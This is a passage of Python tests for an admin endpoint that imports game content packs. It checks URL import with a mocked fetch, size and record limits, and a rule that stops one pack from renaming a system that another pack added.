        assert url == "https://example.invalid/emberhollow.json"
        return json_array_bytes(), "emberhollow.json"

    monkeypatch.setattr(import_service, "fetch_pack", _fake_fetch)

    resp = await admin_client.post(
        "/api/admin/content-packs",
        json={
            "url": "https://example.invalid/emberhollow.json",
            "system_key": "dnd5e",
            "affirmed": True,
            "affirmation_version": AFFIRMATION_VERSION,
        },
    )
    assert resp.status_code == 201, resp.text
    assert resp.json()["pack"]["source"]["url"] == (
        "https://example.invalid/emberhollow.json"
    )
    assert "sha256" in resp.json()["pack"]["source"]
    assert json.loads(json.dumps(resp.json()["pack"]["source"]))["bytes"] > 0


# ── Limits, and one pack beside another ───────────────────────────────────────


async def _import(client: AsyncClient, payload: bytes, **data):
    return await client.post(
        "/api/admin/content-packs",
        files=upload_files(payload, "x.qbpack"),
        data={**AFFIRMED, **data},
    )


async def test_a_member_over_the_limit_is_refused(
    admin_client: AsyncClient, game_systems, monkeypatch
):
    monkeypatch.setattr(questboard, "MAX_MEMBER_BYTES", 10)
    resp = await _import(admin_client, qbpack_bytes(), system_key="dnd5e")
    assert resp.status_code == 400, resp.text


async def test_records_over_the_limit_are_left_out(
    admin_client: AsyncClient, game_systems, monkeypatch
):
    monkeypatch.setattr(import_service, "MAX_RECORDS", 2)
    records = [creature(slug=f"c{n}", name=f"C{n}") for n in range(5)]
    resp = await _import(admin_client, qbpack_bytes(records), system_key="dnd5e")
    assert resp.json()["pack"]["counts"]["records"] == 2


async def test_a_pack_cannot_rename_a_system_another_pack_added(
    admin_client: AsyncClient, game_systems, db
):
    from app.models.game_system import GameSystem

    for key, name in (
        ("first", "Mossrun"),
        ("second", "Hijacked"),
        ("second", "Hijacked"),
    ):
        payload = qbpack_bytes(
            pack_manifest=manifest(key=key, system_key="mossrun"),
            system_json={"key": "mossrun", "name": name},
        )
        resp = await _import(admin_client, payload)
        assert resp.status_code == 201, resp.text
    names = await db.scalars(select(GameSystem.name).where(GameSystem.key == "mossrun"))
    assert names.all() == ["Mossrun"]
